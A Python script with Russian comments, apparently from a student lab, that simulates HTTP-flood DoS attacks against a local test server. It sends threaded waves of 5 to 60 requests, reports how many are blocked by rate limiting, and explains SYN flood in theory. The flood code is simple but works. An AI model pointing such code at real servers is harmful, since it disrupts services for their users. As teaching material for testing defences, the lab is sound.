"""
attack.py — Скрипт симуляции DoS/DDoS-атаки
═══════════════════════════════════════════════
ЧЕЛОВЕК 1 — Моделирование атаки (практическая часть №1)

Запуск:
    python attack.py

Убедитесь что сервер запущен:
    uvicorn main:app --reload --port 8001
"""

import urllib.request
import urllib.error
import threading
import time
import json
from datetime import datetime

# ──────────────────────────────────────────────────────────────────
# Настройки
# ──────────────────────────────────────────────────────────────────
TARGET_URL   = "http://127.0.0.1:8001/api/test"
HEAVY_URL    = "http://127.0.0.1:8001/api/heavy"
STATS_URL    = "http://127.0.0.1:8001/api/stats"

# ──────────────────────────────────────────────────────────────────
# Цвета для консоли (Windows поддерживает через ANSI)
# ──────────────────────────────────────────────────────────────────
RED    = "\033[91m"
GREEN  = "\033[92m"
YELLOW = "\033[93m"
BLUE   = "\033[94m"
CYAN   = "\033[96m"
BOLD   = "\033[1m"
RESET  = "\033[0m"

def color(text, c): return f"{c}{text}{RESET}"

# ──────────────────────────────────────────────────────────────────
# Получить статистику сервера
# ──────────────────────────────────────────────────────────────────
def get_server_stats():
    try:
        with urllib.request.urlopen(STATS_URL, timeout=3) as r:
            return json.loads(r.read())
    except:
        return None

# ──────────────────────────────────────────────────────────────────
# Один HTTP-запрос
# ──────────────────────────────────────────────────────────────────
def send_request(url, results, index):
    start = time.time()
    try:
        with urllib.request.urlopen(url, timeout=5) as r:
            ms = int((time.time() - start) * 1000)
            results[index] = {"status": r.status, "ms": ms, "ok": True}
    except urllib.error.HTTPError as e:
        ms = int((time.time() - start) * 1000)
        results[index] = {"status": e.code, "ms": ms, "ok": False}
    except Exception as e:
        ms = int((time.time() - start) * 1000)
        results[index] = {"status": 0, "ms": ms, "ok": False, "err": str(e)}

# ──────────────────────────────────────────────────────────────────
# Волна атаки — N одновременных запросов
# ──────────────────────────────────────────────────────────────────
def attack_wave(url, count, label):
    results = [None] * count
    threads = []
    for i in range(count):
        t = threading.Thread(target=send_request, args=(url, results, i))
        threads.append(t)

    start = time.time()
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    elapsed = time.time() - start

    ok      = sum(1 for r in results if r and r["ok"])
    blocked = sum(1 for r in results if r and r.get("status") == 429)
    errors  = count - ok - blocked
    avg_ms  = sum(r["ms"] for r in results if r) // max(count, 1)

    print(f"\n  {color('Волна: ' + label, CYAN)}")
    print(f"  Запросов отправлено : {color(str(count), BOLD)}")
    print(f"  ✅ Успешных          : {color(str(ok), GREEN)}")
    print(f"  🚫 Заблокировано     : {color(str(blocked), RED)}")
    print(f"  ❌ Ошибок            : {color(str(errors), YELLOW)}")
    print(f"  ⏱  Среднее время     : {color(str(avg_ms) + ' мс', BLUE)}")
    print(f"  ⏱  Общее время волны : {color(str(round(elapsed, 2)) + ' с', BLUE)}")

    return {"ok": ok, "blocked": blocked, "errors": errors, "avg_ms": avg_ms}

# ──────────────────────────────────────────────────────────────────
# Главное меню
# ──────────────────────────────────────────────────────────────────
def print_header():
    print(color("""
╔══════════════════════════════════════════════════════════╗
║         DoS/DDoS ATTACK SIMULATOR — Учебный стенд       ║
║         Человек 1: Моделирование атаки                   ║
╚══════════════════════════════════════════════════════════╝
""", RED))

def print_menu():
    print(color("\n═══ МЕНЮ АТАК ═══════════════════════════════════════", YELLOW))
    print("  1 — Лёгкая атака      (10 запросов, HTTP Flood)")
    print("  2 — Средняя атака     (30 запросов, HTTP Flood)")
    print("  3 — Тяжёлая атака     (60 запросов, HTTP Flood)")
    print("  4 — Атака на /heavy   (20 запросов, нагрузочный endpoint)")
    print("  5 — Нарастающая атака (волны: 5 → 15 → 30 → 60 запросов)")
    print("  6 — SYN Flood имитация (теоретическое описание + тест)")
    print("  7 — Посмотреть статистику сервера")
    print("  0 — Выход")
    print(color("═══════════════════════════════════════════════════════\n", YELLOW))

def show_server_stats():
    stats = get_server_stats()
    if not stats:
        print(color("  ❌ Сервер недоступен! Запустите: uvicorn main:app --reload --port 8001", RED))
        return
    print(color("\n  📊 СТАТИСТИКА СЕРВЕРА:", CYAN))
    print(f"  Всего запросов    : {color(str(stats.get('total_requests', 0)), BOLD)}")
    print(f"  Заблокировано     : {color(str(stats.get('total_blocked', 0)), RED)}")
    print(f"  Подозрительных    : {color(str(stats.get('total_suspicious', 0)), YELLOW)}")
    print(f"  Заблокир. IP      : {color(str(stats.get('blocked_ips_count', 0)), RED)}")
    print(f"  Статус атаки      : {color('⚠ ДА' if stats.get('attack_detected') else '✅ НЕТ', RED if stats.get('attack_detected') else GREEN)}")
    blocked_ips = stats.get("blocked_ips", [])
    if blocked_ips:
        print(color("  Заблокированные IP:", RED))
        for ip in blocked_ips:
            print(f"    • {ip['ip']}  (осталось: {ip['blocked_until']} с,  запросов: {ip['total_requests']})")

def syn_flood_demo():
    print(color("""
  ══════════════════════════════════════════════════
  📖 SYN FLOOD — Принцип работы (теоретически):
  ══════════════════════════════════════════════════

  Нормальное TCP-соединение (3-way handshake):
    Клиент  →  SYN        →  Сервер
    Клиент  ←  SYN-ACK    ←  Сервер
    Клиент  →  ACK        →  Сервер
    [Соединение установлено]

  SYN Flood атака:
    Атакующий  →  SYN (поддельный IP)  →  Сервер
    Атакующий  ←  SYN-ACK              ←  Сервер
    [Атакующий НЕ отвечает ACK — соединение висит]
    [Сервер ждёт ACK и держит ресурсы занятыми]
    [Тысячи таких соединений → таблица переполнена]
    [Новые легитимные соединения невозможны]

  Имитация через HTTP-запросы без завершения:
""", CYAN))

    print("  Отправляем 25 запросов к /api/heavy (медленный endpoint)...")
    results = attack_wave(HEAVY_URL, 25, "SYN Flood имитация (медленные запросы)")
    print(color("""
  Вывод: сервер занят обработкой «висящих» запросов,
  новые соединения обрабатываются с задержкой или блокируются.
""", YELLOW))

def escalating_attack():
    print(color("\n  🌊 НАРАСТАЮЩАЯ АТАКА — имитация реального DDoS", RED))
    print("  Атака будет нарастать волнами...\n")

    waves = [
        (5,  "Волна 1 — разведка (5 запросов)"),
        (15, "Волна 2 — начало атаки (15 запросов)"),
        (30, "Волна 3 — интенсивная атака (30 запросов)"),
        (60, "Волна 4 — пиковая атака (60 запросов)"),
    ]

    all_results = []
    stats_before = get_server_stats()

    for count, label in waves:
        result = attack_wave(TARGET_URL, count, label)
        all_results.append(result)
        print(f"  {color('Пауза 2 секунды...', YELLOW)}")
        time.sleep(2)

    stats_after = get_server_stats()

    # Итоговая таблица
    print(color("""
  ══════════════════════════════════════════════════
  📊 ИТОГОВАЯ ТАБЛИЦА НАРАСТАЮЩЕЙ АТАКИ:
  ══════════════════════════════════════════════════""", CYAN))
    print(f"  {'Волна':<30} {'Запросов':>10} {'Успешных':>10} {'Блок':>8} {'Мс':>8}")
    print("  " + "─" * 70)
    for i, (r, (_, label)) in enumerate(zip(all_results, waves)):
        total = r['ok'] + r['blocked'] + r['errors']
        print(f"  {label:<30} {total:>10} {r['ok']:>10} {r['blocked']:>8} {r['avg_ms']:>7}мс")

    if stats_before and stats_after:
        delta = stats_after.get('total_requests', 0) - stats_before.get('total_requests', 0)
        print(color(f"\n  Всего запросов за атаку : {delta}", BOLD))
        print(color(f"  Сервер обнаружил атаку  : {'ДА ⚠' if stats_after.get('attack_detected') else 'НЕТ'}", RED))

# ──────────────────────────────────────────────────────────────────
# Точка входа
# ──────────────────────────────────────────────────────────────────
def main():
    # Включить ANSI цвета в Windows
    import os
    os.system("")

    print_header()

    # Проверить доступность сервера
    print("  Проверка соединения с сервером...")
    stats = get_server_stats()
    if not stats:
        print(color("  ❌ Сервер недоступен!", RED))
        print(color("  Запустите в другом терминале: uvicorn main:app --reload --port 8001", YELLOW))
        input("\n  Нажмите Enter для выхода...")
        return
    print(color("  ✅ Сервер доступен!\n", GREEN))

    while True:
        print_menu()
        choice = input("  Выберите режим атаки (0-7): ").strip()

        if choice == "0":
            print(color("\n  Выход из симулятора атак.\n", YELLOW))
            break
        elif choice == "1":
            print(color("\n  Запуск лёгкой атаки...", RED))
            attack_wave(TARGET_URL, 10, "HTTP Flood лёгкий (10 запросов)")
        elif choice == "2":
            print(color("\n  Запуск средней атаки...", RED))
            attack_wave(TARGET_URL, 30, "HTTP Flood средний (30 запросов)")
        elif choice == "3":
            print(color("\n  Запуск тяжёлой атаки...", RED))
            attack_wave(TARGET_URL, 60, "HTTP Flood тяжёлый (60 запросов)")
        elif choice == "4":
            print(color("\n  Атака на тяжёлый endpoint...", RED))
            attack_wave(HEAVY_URL, 20, "Heavy endpoint атака (20 запросов)")
        elif choice == "5":
            escalating_attack()
        elif choice == "6":
            syn_flood_demo()
        elif choice == "7":
            show_server_stats()
        else:
            print(color("  Неверный выбор, попробуйте снова.", YELLOW))

        input(color("\n  Нажмите Enter чтобы продолжить...", YELLOW))

if __name__ == "__main__":
    main()
